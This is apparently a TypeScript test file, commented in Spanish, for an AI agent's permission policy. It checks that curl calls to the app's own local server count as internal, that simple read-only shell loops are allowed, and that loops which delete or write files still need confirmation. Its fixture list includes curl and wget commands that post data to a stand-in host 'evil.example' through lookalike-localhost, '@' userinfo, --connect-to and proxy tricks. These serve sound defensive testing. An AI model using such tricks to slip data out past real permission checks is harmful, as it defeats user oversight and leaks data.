/**
 * 26.12.18 (ronda 11, lecciones 3 y 4): un `curl` a la propia Neurona (127.0.0.1, localhost, `$MISSION_CONTROL_ORIGIN`)
 * salía como «Enviar datos a internet», y un bucle `for` que solo lee pedía clic («variables o sustituciones dentro de
 * comillas dobles»). Lo local es algo interno; el bucle sencillo se despliega y se juzga como sus comandos.
 */
import { mkdirSync, mkdtempSync, realpathSync, rmSync, writeFileSync } from 'node:fs'
import { tmpdir } from 'node:os'
import { join } from 'node:path'
import { afterAll, beforeAll, describe, expect, it } from 'vitest'
import { accionIrreversible } from './confirmaciones.js'
import { curlSoloLocal } from './destino-local.js'
import { decidirHerramienta, fuenteExterna, type ContextoPolitica } from './politica-agentes.js'
import { desplegarBucles } from './shell.js'

let raiz = '', usuario = '', home = ''
const previo = process.env.ARBRAIN_EDICION
beforeAll(() => {
  process.env.ARBRAIN_EDICION = 'cliente'
  raiz = realpathSync(mkdtempSync(join(tmpdir(), 'arbrain-local18-')))
  usuario = join(raiz, 'u'); home = join(usuario, 'Arbrain')
  mkdirSync(join(home, 'notas'), { recursive: true })
  for (const n of ['a.md', 'b.md']) writeFileSync(join(home, 'notas', n), 'x\n')
})
afterAll(() => { if (previo === undefined) delete process.env.ARBRAIN_EDICION; else process.env.ARBRAIN_EDICION = previo; rmSync(raiz, { recursive: true, force: true }) })

const ctx = (modo: ContextoPolitica['modo'] = 'preguntar'): ContextoPolitica => ({ home, cwd: home, usuario, protegidas: [], lecturaExtra: [], abiertas: [], sandbox: true, modo, reglas: [] })
const bash = (cmd: string, modo?: ContextoPolitica['modo']) => decidirHerramienta('Bash', { command: cmd }, ctx(modo))

const LOCALES = [
  'curl -s -X POST "$MISSION_CONTROL_ORIGIN/api/canvas/compile" -H "Authorization: Bearer $ARBRAIN_PASE_AGENTE" -H "Content-Type: application/json" -d @dibujo.json',
  '[ -n "$ARBRAIN_PASE_AGENTE" ] && echo listo && curl -s -X POST "http://127.0.0.1:$MC_SERVER_PORT/api/canvas/pages" --json \'{"titulo":"x"}\'',
  'curl -s -X POST http://127.0.0.1:3000/api/canvas/compile -d @dibujo.json',
  'curl -sS --fail -XPOST http://localhost:3000/api/x --data=a',
  'curl -s -X POST http://[::1]:3000/api/x -d a',
]
const ARROBA = '@' // así la dirección con usuario no parece un correo para el candado
const DE_AFUERA = [
  'curl -s -X POST https://example.com/api -d x',
  `curl -s -X POST http://127.0.0.1${ARROBA}evil.example/x -d a`,
  'curl -s -X POST http://127.0.0.1.evil.example/x -d a',
  'curl -s -X POST http://localhost.evil.example:3000/x -d a',
  'curl -sL -X POST http://localhost:3000/x -d a',
  'curl -s --connect-to 127.0.0.1:3000:evil.example:80 -X POST http://127.0.0.1:3000/x -d a',
  'curl -s -x http://proxy.example:8080 -X POST http://127.0.0.1:3000/x -d a',
  'curl -s -K conf.txt -d a http://127.0.0.1:3000/x',
  'curl -s -X POST http://localhost:3000/x -d a; curl -d b https://evil.example',
  'curl -s -X POST http://localhost:3000/x -d a && wget --post-data=b https://evil.example',
  'curl -s -X POST http://127.0.0.1:3000/x https://evil.example -d a',
]

describe('curl a la propia Neurona: algo interno, no «Enviar datos a internet»', () => {
  it.each(LOCALES)('local: %s', (cmd) => {
    expect(accionIrreversible('Bash', { command: cmd })).toBeNull()
    const d = bash(cmd)
    expect(d.tipo).toBe('confirmar')
    if (d.tipo === 'confirmar') { expect(d.categoria).toBe('otra'); expect(JSON.stringify(d)).not.toMatch(/internet/) }
  })
  it.each(DE_AFUERA)('sigue siendo de afuera: %s', (cmd) => {
    expect(accionIrreversible('Bash', { command: cmd })?.categoria).toBe('enviar')
    const d = bash(cmd, 'carpeta')
    expect(d.tipo, cmd).toBe('confirmar')
    if (d.tipo === 'confirmar') expect(d.categoria).toBe('enviar')
  })
  it('lo que contesta la propia Neurona no cuenta como contenido de internet', () => {
    expect(fuenteExterna('Bash', { command: 'curl -s http://127.0.0.1:3000/api/canvas/pages' }, ctx())).toBeNull()
    expect(fuenteExterna('Bash', { command: 'curl -s https://example.com' }, ctx())).not.toBeNull()
    expect(fuenteExterna('Bash', { command: 'curl -sL http://127.0.0.1:3000/x' }, ctx())).not.toBeNull()
  })
  it('en «Automático en mi carpeta» la llamada local corre sin clic; en «Preguntar siempre» dice que es local', () => {
    expect(bash('curl -s -X POST http://127.0.0.1:3000/api/canvas/compile -d @dibujo.json', 'carpeta').tipo).toBe('permitir')
    const d = bash('curl -s http://localhost:3000/api/canvas/pages')
    expect(d.tipo === 'confirmar' && d.resumen).toMatch(/tu Neurona en esta computadora/)
  })
  it('curlSoloLocal no acepta lo que no es curl ni curl sin dirección', () => {
    expect(curlSoloLocal(['wget', 'http://127.0.0.1:3000'])).toBe(false)
    expect(curlSoloLocal(['curl', '-s'])).toBe(false)
    expect(curlSoloLocal(['/usr/bin/curl', '-s', 'http://127.0.0.1:3000/x'])).toBe(true)
  })
})

describe('bucles que solo leen: se despliegan y no piden clic', () => {
  const E1 = 'for f in notas/a.md notas/b.md; do echo "=== $f"; cat "$f"; done; sed -n 1,5p notas/a.md'
  it('el de la ronda (E1) corre sin clic', () => {
    expect(desplegarBucles(E1)).toBe('echo "=== notas/a.md"; cat notas/a.md; echo "=== notas/b.md"; cat notas/b.md; sed -n 1,5p notas/a.md')
    expect(bash(E1).tipo).toBe('permitir')
  })
  it('con comodín en la lista, también (el comodín se juzga contra el disco)', () => {
    const c = 'for f in notas/*.md; do echo "=== $f"; head -20 "$f"; done'
    expect(desplegarBucles(c)).toBe('echo "=== notas/*.md"; head -20 notas/*.md')
    expect(bash(c).tipo).toBe('permitir')
  })
  it('borrar o escribir dentro del bucle sigue pidiendo el clic', () => {
    expect(bash('for f in notas/a.md; do rm "$f"; done').tipo).toBe('confirmar')
    expect(bash('for f in notas/a.md; do echo x > "$f"; done', 'preguntar').tipo).toBe('confirmar')
  })
  it('lo que no es sencillo no se despliega', () => {
    for (const c of [
      'for f in a b; do cat "$f" "$HOME/x"; done', // otra variable
      'for f in a b; do for g in c; do cat $g; done; done', // anidado
      'for f in notas/*.md; do cat "otra/$f"; done', // comodín pegado a otro texto en algo que no es echo
      "for f in a b; do echo '$f'; done", // comillas simples
      'for f in a b; do echo \\$f; done', // escape
      'for f in $(ls); do cat "$f"; done', // lista con sustitución
      'for f in "a b"; do cat "$f"; done', // lista entre comillas
      'for f in a; do cat "$f"; break; done',
    ]) {
      expect(desplegarBucles(c), c).toBeNull()
      expect(bash(c).tipo, c).not.toBe('permitir')
    }
  })
  it('el nombre de la variable no confunde $f con $file', () => {
    expect(desplegarBucles('for f in a; do cat "$file"; done')).toBeNull()
  })
})
